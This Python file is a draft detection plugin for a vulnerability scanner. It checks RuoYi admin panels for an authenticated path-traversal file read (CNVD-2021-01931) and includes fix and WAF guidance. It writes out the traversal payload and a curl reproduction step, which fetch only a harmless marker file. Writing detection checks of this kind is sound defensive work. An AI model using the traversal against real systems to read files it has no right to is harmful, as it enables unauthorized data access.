# -*- coding: utf-8 -*-
"""若依后台任意文件读取（路径穿越）（CNVD-2021-01931）—— plugin_factory 模板草稿（未审核，不进入 plugins/）。

判定权在引擎：本插件只返回三态 ScanResult，模板不直接决定最终报告。
只读探测：登录后 GET 下载接口携带路径穿越 payload，仅读取预先约定的本机标记文件。
"""

from __future__ import annotations

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from config import settings
from core.http import join_url
from core.login_chain import isolated_auth_session
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase


class Cnvd202101931FileReadPlugin(PluginBase):
    """若依后台任意文件读取（路径穿越） 检测插件（plugin_factory 草稿）"""

    name = "若依后台任意文件读取（路径穿越）"
    cve = "CNVD-2021-01931"
    cve_published = ""
    source = "CNVD"
    severity = "high"
    category = "vuln"
    description = "RuoYi < v4.5.1 的 GET /common/download/resource 未校验 resource 参数中的 ../，登录后可路径穿越读取 uploadPath 之外的本机文件（CNVD-2021-01931）"
    fix = "升级到 RuoYi v4.5.1+（官方提交 18f6366f2e 增加 FileUtils.checkAllowDownload 拦截 .. 与扩展名白名单）"
    fix_detail = "【升级方案】升级 RuoYi 至 v4.5.1 及以上\n【代码修复】CommonController.resourceDownload 调用 FileUtils.checkAllowDownload(resource)，拒绝包含 .. 的路径并校验扩展名白名单\n【配置加固】将 ruoyi.profile 指向独立目录并限制进程文件系统权限\n【WAF 规则】拦截 /common/download/resource 中 resource 参数包含 ../ 的请求\n【合规】OWASP A01:2021 失效的访问控制；等保2.0 8.1.3 访问控制"
    reproduce = "# 1. 用任意已登录后台账号登录（本机验证用 admin:admin123）\n# 2. 请求 download/resource，resource 指向 uploadPath 上级的标记文件\ncurl -b c.txt 'http://target/common/download/resource?resource=/profile/../factory_traversal_marker.txt'\n# 预期（漏洞版）：返回标记文件内容\n# 预期（修复版）：checkAllowDownload 拒绝，响应无文件内容"
    affected_versions = ">=3.0,<4.5.1"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "lfi"
    requires_auth = False
    anonymous_probe = False
    path_scope = "api"
    supports_waf_bypass = False

    _ENDPOINT = "/common/download/resource"
    _PARAM_NAME = "resource"
    _PAYLOAD = "/profile/../factory_traversal_marker.txt"
    _MARKER = "RUOYI_FACTORY_TRAVERSAL_MARKER_20261227"

    def verify(self, target, session):
        creds = resolve_surface_account(session)
        if not creds:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                evidence="缺少探测账号，需 --surface-account user:pass 提供，无法验证路径穿越",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )
        low_user, low_pass = creds
        with isolated_auth_session(
            target,
            low_user,
            low_pass,
            timeout=settings.RuoYiAuth.TIMEOUT,
            parent=session,
        ) as (isolated, ok_login, reason):
            if not ok_login:
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    evidence=f"探测账号 {low_user} 登录失败：{reason}",
                    unknown_reason=UnknownReason.AUTH_WALL.value,
                )
            base_url = join_url(target, self._ENDPOINT)
            url = f"{base_url}?{self._PARAM_NAME}={self._PAYLOAD}"
            try:
                resp = isolated.get(url)
                body = resp.text or ""
                status_code = resp.status_code
            except Exception as exc:
                emit(no(f"{self.name}（网络异常）"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=base_url,
                    evidence=f"请求异常: {exc}",
                    unknown_reason=UnknownReason.UNREACHABLE.value,
                )
            if self._MARKER in body:
                emit(ok(f"存在 {self.name}"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=base_url,
                    evidence=f"探测账号 {low_user} 通过下载接口路径穿越读取到标记文件内容",
                    fix=self.fix,
                    extra={
                        "method": "GET",
                        "path": self._ENDPOINT,
                        "vuln_type": self.vuln_type,
                        "plugin_name": "cnvd_2021_01931_file_read",
                    },
                )
            if "formLogin" in body or "请先登录" in body:
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=base_url,
                    evidence="下载接口返回登录页，会话未生效，无法判定",
                    unknown_reason=UnknownReason.AUTH_WALL.value,
                )
            emit(no(f"不存在 {self.name}"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_SAFE,
                url=base_url,
                evidence=f"探测账号 {low_user} 路径穿越请求未返回约定标记（HTTP {status_code}）",
                extra={
                    "method": "GET",
                    "path": self._ENDPOINT,
                    "negatives": ["path_traversal_blocked_or_not_reflected"],
                },
            )
